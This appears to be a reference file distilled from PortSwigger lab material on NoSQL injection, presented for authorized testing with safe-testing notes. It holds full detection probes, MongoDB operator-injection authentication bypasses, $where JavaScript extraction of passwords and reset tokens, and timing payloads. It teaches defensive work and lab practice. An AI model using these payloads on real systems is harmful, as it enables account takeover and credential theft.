# NoSQL Injection

> Reference only — distilled from PortSwigger Web Security Academy learning pages. This file never grants authorization for any target. Test only systems you own or have explicit permission to test.

## Sources

- Topic page: https://portswigger.net/web-security/nosql-injection
- Lab pages consulted via official excerpts: https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-data and https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields (detection and bypass-authentication lab pages were identified by URL in search results but their full text was not fetched — see Coverage).
- No cheat-sheet page exists for this topic in the material consulted; all payloads below are distilled from the topic page and the lab excerpts above. No NoSQL cheat-sheet URL is claimed.
- Date read: 2026-11-14.

## When and where to test

NoSQL injection lives where controllable input reaches a NoSQL query unsafely. Unlike SQL, there is no universal query language: each database has its own API language, query syntax, and data structures, so probes must be adapted to the target's language (PortSwigger's material focuses on MongoDB, the most widely used NoSQL database). Two distinct vulnerability types, tested differently:

- Syntax injection — input breaks the query syntax so injected code/conditions run. Methodology resembles SQL injection: break syntax, confirm conditional behavior, override conditions. Test anywhere a string value flows into a query: category/filter parameters, lookup parameters, search fields, URL parameters, and JSON string properties.
- Operator injection — input supplies NoSQL query operators (or objects containing them) that reshape the query. Test anywhere the application accepts structured input: JSON request bodies (login forms, APIs), and URL parameters where bracket syntax (`field[$ne]=…`) may be parsed into objects. If URL forms fail, try converting the request to POST + JSON (see test case 2).

Where to look first: product/category filters and lookup endpoints (syntax injection), login endpoints accepting JSON (operator injection / auth bypass), user-lookup endpoints that display roles or account details (data extraction via `$where`/JavaScript), and password-reset flows (hidden fields such as reset tokens can be enumerable even when the account itself is locked). MongoDB-specific notes: flexible schemas mean field names may be unknown and must be discovered (dictionary attack or `Object.keys()` enumeration); some operators/functions (`$where`, `mapReduce()`) evaluate JavaScript, which turns injection into a data-extraction and potentially code-execution channel; timing-based detection applies when errors cause no response difference.

Choose the technique by signal: error/anomaly on fuzz input → syntax injection path; structured input accepted → operator injection path; no response difference → timing path (`$where` + `sleep`/busy-wait); unknown field names → `Object.keys()` enumeration before value extraction.

## Detection probes

Run in order, minimal to deep. Capture a baseline response first and compare on every probe. Adapt fuzz strings to the injection context (URL-encoded in URLs, JSON-escaped in JSON bodies) or you will only trigger validation errors and never reach the query.

1. Fuzz string (MongoDB): submit the PortSwigger MongoDB fuzz string in the value: `'"`{\r;$Foo}\n$Foo \xYZ` + null byte — URL-encoded in a URL parameter (`'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00`), JSON-escaped in a JSON property (`'\"`{\r;$Foo}\n$Foo \\xYZ\u0000`). Any change from baseline (error, status, content) suggests input is not adequately filtered.
2. Single character: submit `'` alone. In the teaching example this produces `this.category == '''` — an unterminated string. A syntax-error response suggests the quote broke the query. Confirm by submitting an escaped/valid form (e.g. input that yields `this.category == '\''`); if no error occurs, the application is likely processing the input as query syntax.
3. Boolean pair (syntax): `' && 0 && 'x` (false) vs `' && 1 && 'x` (true). Different behavior between the two indicates injected boolean logic reaches a server-side query.
4. Always-true override: `'||'1'=='1`. If the response now returns all items (including hidden/unknown categories), conditions can be overridden. WARNING: prefer narrow probes on live targets — an always-true condition can flow into update/delete paths (see Safe-testing notes).
5. Null-byte truncation: append `%00` (e.g. `fizzy'%00`). If trailing query conditions (such as a `released == 1` restriction) stop applying, MongoDB is ignoring characters after the null byte.
6. Operator probe (JSON): replace a string value with a nested operator object, e.g. `{"username":{"$ne":"invalid"},"password":"peter"}`. A changed response (different user, login behavior, error) indicates operators are processed. Test each field separately first, then combined.
7. Operator probe (URL): `username[$ne]=invalid`. If this fails, convert GET → POST, set `Content-Type: application/json`, move the input into a JSON body, and retry the nested-object form (a Content Type Converter extension automates this conversion).
8. `$where` evaluation probe: add `"$where":"0"` vs `"$where":"1"` to a JSON request. A response difference indicates injected JavaScript in `$where` is evaluated. This is the gateway to field-name and value extraction.
9. `$regex` probe: `{"username":"admin","password":{"$regex":"^.*"}}`. A response different from a wrong-password response indicates `$regex` is processed and can be used for character-by-character extraction.
10. Timing probe: establish baseline load time over several requests, then send `{"$where": "sleep(5000)"}`. A ~5s slowdown indicates successful injection where error-based signals are absent. Conditional timing forms are in Payloads.

## Test cases

### 1. Detecting NoSQL injection — Apprentice

- Technique taught: syntax-injection detection on a category filter — break the query, confirm conditional behavior, override the restriction to reveal unreleased products.
- Steps: (a) Baseline: browse a category (e.g. Gifts/Pets) and note the products shown. (b) Append `'` to the category value; observe a 500/server error indicating the quote broke query syntax (in the lab the error reflects a MongoDB/JavaScript syntax problem). (c) Confirm conditional behavior with the false/true pair: `' && 0 && 'x` vs `' && 1 && 'x` — behavior must differ. (d) Override with an always-true condition: `'||'1'=='1` (URL-encoded when sent in the URL). Unreleased products appear alongside released ones. (e) Alternative override where a trailing restriction exists: null-byte truncation (`category=fizzy'%00`) to drop conditions after the null byte.
- Key payloads: `'` ; `' && 0 && 'x` ; `' && 1 && 'x` ; `'||'1'=='1` ; `fizzy'%00`.
- Confirm: the true/false pair toggles behavior, and the override returns rows the baseline hid. Record the error response as the detection evidence; do not rely on the error text alone without the conditional pair.

### 2. Exploiting NoSQL operator injection to bypass authentication — Apprentice

- Technique taught: operator injection against a JSON login — `$ne`/`$in` objects in place of strings reshape the credential query so authentication succeeds without valid credentials.
- Steps: (a) Log in with valid low-privilege credentials and intercept the JSON login request: `{"username":"wiener","password":"peter"}`. (b) Probe one field: `{"username":{"$ne":"invalid"},"password":"peter"}` — a changed response shows the operator is processed. (c) Bypass with both fields: `{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}`. The query matches all credentials where neither field equals `invalid`, logging in as the first user in the collection. (d) To target a specific account, use `$in` with candidate admin names: `{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}`. (e) If the endpoint only takes URL parameters, try `username[$ne]=invalid` first; if that fails, convert to POST + `application/json` and inject operators in the JSON body.
- Key payloads: `{"username":{"$ne":"invalid"},"password":"peter"}` ; `{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}` ; `{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}` ; `username[$ne]=invalid`.
- Confirm: authenticated session as another (ideally the first/administrative) user without knowing its password. Record which account was reached — `$ne`-only bypass lands on the first collection document, which may not be the admin; the `$in` form is the targeted variant.

### 3. Exploiting NoSQL injection to extract data — Practitioner

- Technique taught: syntax injection with JavaScript conditions in a user-lookup endpoint, extracting the `administrator` password character by character via boolean responses and Intruder automation.
- Steps: (a) Log in as a low-privilege user; find `GET /user/lookup?user=wiener` in proxy history and send it to Repeater. (b) Submit `'` in `user`; observe an error suggesting unsanitized input. (c) Submit a valid JavaScript payload, e.g. `wiener'+'`, and confirm it returns `wiener`'s account details — injection is occurring. (d) Confirm boolean control: false condition `wiener' && '1'=='2` (no details) vs true condition (details returned). (e) Check the target field: `administrator' && this.password.length < 30 || 'a'=='b` (adapt the comparison to bound the length). (f) Send to Intruder, cluster-bomb attack: position 1 = character index (0–7 in the lab, i.e. 8 characters), position 2 = candidate characters (lowercase a–z in the lab; widen the alphabet on real targets only as needed). (g) Sort results by position then length; one true response per position spells the password. (h) Log in as `administrator` with the recovered password (lab completion step).
- Key payloads: `wiener'+'` ; `wiener' && '1'=='2` ; `administrator' && this.password.length < 30 || 'a'=='b` ; extraction form from the topic page: `admin' && this.password[0] == 'a' || 'a'=='b` ; digit check: `admin' && this.password.match(/\d/) || 'a'=='b`.
- Confirm: each position yields exactly one true response, and the assembled value authenticates (lab) or is otherwise verified. Keep the alphabet and position range minimal on live targets; stop once the finding is proven rather than extracting full secrets.

### 4. Exploiting NoSQL operator injection to extract unknown fields — Practitioner

- Technique taught: operator injection + `$where` JavaScript to enumerate unknown field names with `Object.keys()`, discover a hidden password-reset-token field, extract its value, and take over a locked account (`carlos`) via the reset flow.
- Steps: (a) Attempt login as `carlos` with an invalid password: `Invalid username or password`. (b) In Repeater, replace the password value with `{"$ne":"invalid"}` (keeping username `carlos`); the response changes to `Account locked`. The account is inaccessible, but the changed message proves the `$ne` operator is accepted — and the locked-vs-invalid distinction becomes the boolean oracle for everything that follows. (c) Observe the password-reset flow in the browser: it requires email verification, so a direct reset is not possible — the token must be extracted instead. (d) Test JavaScript evaluation: add `"$where":"0"` vs `"$where":"1"` to the login JSON; differing responses confirm `$where` JavaScript runs. (e) Enumerate field names in Intruder (cluster bomb): `"$where":"Object.keys(this)[1].match('^.{N}c.*')"` with position 1 = character index and position 2 = candidate character (numbers + lowercase + uppercase). Sort by position then length; `Account locked` responses spell the field name (e.g. index 1 → `username`). Repeat for each index (`[0]`, `[1]`, `[2]`, …) to list all fields; one will be the password-reset-token field. (f) Probe the discovered token field name as a parameter on the relevant endpoints to confirm how it is consumed. (g) Extract the token value with the same cluster-bomb pattern against the field value: `"$where":"this.<TOKEN-FIELD>.match('^.{N}c.*')"` (field access via `this`), sorting `Account locked` responses to assemble the token. (h) Submit the token to the reset endpoint (e.g. `GET /forgot-password?token=…` form per the application) and set a new password for `carlos`.
- Key payloads: password `{"$ne":"invalid"}` ; `"$where":"0"` / `"$where":"1"` ; `"$where":"Object.keys(this)[1].match('^.{0}a.*')"` (index/character positions parameterized) ; `"$where":"this.<FIELD>.match('^.{0}a.*')"`.
- Confirm: field names assemble cleanly with exactly one oracle-hit per position, the token field is identified among them, and the extracted token drives the reset. Note the ordering dependency observed in third-party writeups (request the reset before brute-forcing the token field, or the field may be absent/empty) — verify behavior on the target rather than assuming it. On live targets, do not complete a password reset on another user's account; proving token-field extraction to the oracle stage is sufficient evidence — stop before account takeover.

## Bypass library

Grouped by the defense or obstacle each bypass defeats. All techniques come from the NoSQL topic page and the lab excerpts above.

### String-only validation / type expectations

- Condition: the application expects string values but passes request data straight into the query object. Bypass: substitute a nested operator object for the string. Variant: `{"username":"wiener"}` → `{"username":{"$ne":"invalid"}}`. The operator object survives where a crafted string would be escaped or rejected.
- Condition: URL parameters are parsed as flat strings. Bypass: bracket syntax to smuggle an operator object. Variant: `username=wiener` → `username[$ne]=invalid`. If the parser does not honor brackets, convert the request (next entry).
- Condition: endpoint only accepts URL-encoded or GET input. Bypass: convert GET → POST, set `Content-Type: application/json`, put the input in a JSON body, and inject operators there. A Content Type Converter extension automates the conversion.

### Unknown schema / hidden fields

- Condition: field names are unknown (flexible schema) and guessing fails. Bypass: `Object.keys(this)[N].match('^.{i}c.*')` via `$where` to extract each field name character by character, without guessing. Variant: dictionary attack over candidate field names using existence probes (below) when `$where` is unavailable.
- Condition: need to test whether a field exists without `$where`. Bypass: existence probes comparing a known field, a candidate field, and a nonexistent field: `admin' && this.username!='` vs `admin' && this.password!='` vs `admin' && this.foo!='`. If the candidate behaves like the known field and unlike the nonexistent field, it exists.

### No error / no content differential

- Condition: triggering errors causes no response difference. Bypass: timing-based injection. Variants: `{"$where": "sleep(5000)"}` for unconditional delay; conditional busy-wait forms: `admin'+function(x){var waitTill = new Date(new Date().getTime() + 5000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'` and `admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'`. Establish a baseline load time first.
- Condition: direct login is blocked (account locked) so the normal success oracle is unavailable. Bypass: use the lock message itself as the boolean oracle — `Account locked` (condition true / query matched the locked account) vs `Invalid username or password` (condition false). This is the test case 4 primitive.

### Trailing query conditions (visibility restrictions)

- Condition: a trailing condition (e.g. `this.released == 1`) hides rows and cannot be commented out. Bypass: null-byte truncation — `fizzy'%00` — so MongoDB ignores everything after the null character. Variant: always-true override `'||'1'=='1` to make the whole condition true regardless of trailing terms (use narrowly on live targets).

### JavaScript execution unavailable in the original query

- Condition: the original query uses no operator that runs JavaScript. Bypass: inject `$where` yourself as an additional parameter and test `0` vs `1` for evaluation; if it runs, `keys()`/`match()` extraction and timing attacks become available even though the original query was operator-free.

## Payloads

Grouped by function. URL-encode when injecting via URL parameters; JSON-escape when injecting via JSON properties.

### Fuzz / syntax-break probes (MongoDB)

- Fuzz string (raw): `'"`{\r;$Foo}\n$Foo \xYZ` + null byte
- Fuzz string (URL-encoded): `'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00`
- Fuzz string (JSON-escaped): `'\"`{\r;$Foo}\n$Foo \\xYZ\u0000`
- Single quote: `'`
- Escaped/valid quote form: input yielding `this.category == '\''`

### Boolean conditions / overrides (syntax injection)

- False: `' && 0 && 'x` ; True: `' && 1 && 'x`
- Always-true override: `'||'1'=='1` → `this.category == 'fizzy'||'1'=='1'`
- Null-byte truncation: `fizzy'%00` → `this.category == 'fizzy'\u0000' && this.released == 1`
- Valid-JS confirmation: `wiener'+'`
- Boolean pair (lookup): `wiener' && '1'=='2` (false) vs true-form equivalent

### Operator injection (JSON)

- Probe: `{"username":{"$ne":"invalid"},"password":"peter"}`
- Auth bypass: `{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}`
- Targeted: `{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}`
- URL form: `username[$ne]=invalid`
- `$regex` probe: `{"username":"admin","password":{"$regex":"^.*"}}`
- `$regex` char check: `{"username":"admin","password":{"$regex":"^a.*"}}`

### `$where` / JavaScript extraction

- Evaluation probe: `{"username":"wiener","password":"peter","$where":"0"}` vs `"$where":"1"`
- First-char check: `admin' && this.password[0] == 'a' || 'a'=='b`
- Regex/match check: `admin' && this.password.match(/\d/) || 'a'=='b`
- Length bound: `administrator' && this.password.length < 30 || 'a'=='b`
- Field existence: `admin' && this.password!='` (compare `this.username` known-good vs `this.foo` nonexistent)
- Field-name enumeration: `"$where":"Object.keys(this)[0].match('^.{0}a.*')"` (vary index `[N]`, position, character)
- Field-value extraction: `"$where":"this.<FIELD>.match('^.{0}a.*')"` (vary position/character; `this` refers to the matched document)

### Timing-based injection

- Unconditional: `{"$where": "sleep(5000)"}`
- Conditional busy-wait: `admin'+function(x){var waitTill = new Date(new Date().getTime() + 5000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'`
- Conditional sleep: `admin'+function(x){if(x.password[0]==="a"){sleep(5000)};}(this)+'`

### Operators referenced (MongoDB)

- `$where` — matches documents satisfying a JavaScript expression (JS execution channel).
- `$ne` — matches values not equal to the given value (auth bypass, oracle).
- `$in` — matches any value in the given array (targeted account selection).
- `$regex` — matches values against a regular expression (character-by-character extraction without JavaScript).

## Impact notes

A confirmed finding proves input reshapes NoSQL queries. Per the topic page, consequences can include: bypassing authentication or protection mechanisms (including landing in another user's session, potentially an administrator's); extracting or editing data (credentials, hidden fields, reset tokens); denial of service; and executing code on the server where JavaScript-evaluating operators/functions (`$where`, `mapReduce()`) are reachable. The unknown-fields pattern additionally proves full account takeover is reachable via reset-token extraction when the token field is enumerable. As with SQL injection, state only what the evidence shows: an operator-accepted response proves injection; a recovered session or token proves the higher impact.

## Safe-testing notes

- Read-only proofs on live targets: use boolean/timing oracles and minimal extraction. Never write, update, or delete documents via injection, and never complete a password reset or takeover on another user's account — proving the token field is extractable to the oracle stage is sufficient.
- Avoid bare always-true conditions on live targets: the same input can flow into update/delete queries and cause accidental data loss. Prefer narrow `&&` conditions and single-field probes.
- Minimize extraction: one field name, one character position, or one token prefix proves the channel. Do not enumerate full passwords/tokens or bulk records.
- Timing payloads: use short delays (a few seconds), establish baselines, and keep request volume low — `sleep`/busy-wait loops consume database resources and can degrade the application (denial of service by accident).
- `$where` JavaScript runs in the database: keep injected expressions to simple comparisons/matches. Never run destructive, looping-unbounded, or system-accessing JavaScript.
- OOB/egress: NoSQL labs in this topic do not use collaborator exfiltration; do not introduce outbound channels on live targets without explicit scope for them.
- If a probe causes widespread errors, lockouts, or slowness, stop, preserve evidence, and report — account-lock oracles in particular can lock real accounts, so prefer your own test accounts wherever the program provides them.

## Coverage

- Labs enumerated: 4 (2 Apprentice, 2 Practitioner), matching the briefed list exactly: Detecting NoSQL injection; Exploiting NoSQL operator injection to bypass authentication; Exploiting NoSQL injection to extract data; Exploiting NoSQL operator injection to extract unknown fields. No additional NoSQL lab published after the briefed list was found in any source consulted (track summaries as recent as Oct 2026 still list 4); none removed or renamed.
- Pages fetched in full: the NoSQL injection topic page (all sections: syntax injection, operator injection, exfiltration, field identification, `$where` injection, timing-based injection, prevention). Lab solution steps for the two Practitioner labs were read from official PortSwigger lab-page excerpts returned by search.
- Gaps (recorded, not invented): (1) The two Apprentice lab pages (detection, bypass authentication) were identified by URL but their full text was not fetched because the fetch service became rate-limited (upstream 429) during this session; their techniques are fully covered by the topic page sections that teach them, and their objectives are corroborated by the lab titles and multiple independent summaries — no lab-specific step beyond the topic-page technique is claimed for them. (2) No cheat-sheet page was identified for this topic; none is cited. (3) The "All labs" listing page renders via script and returned headings only, so the count of 4 was verified against the topic structure and multiple independent 2026 track summaries rather than the listing itself.
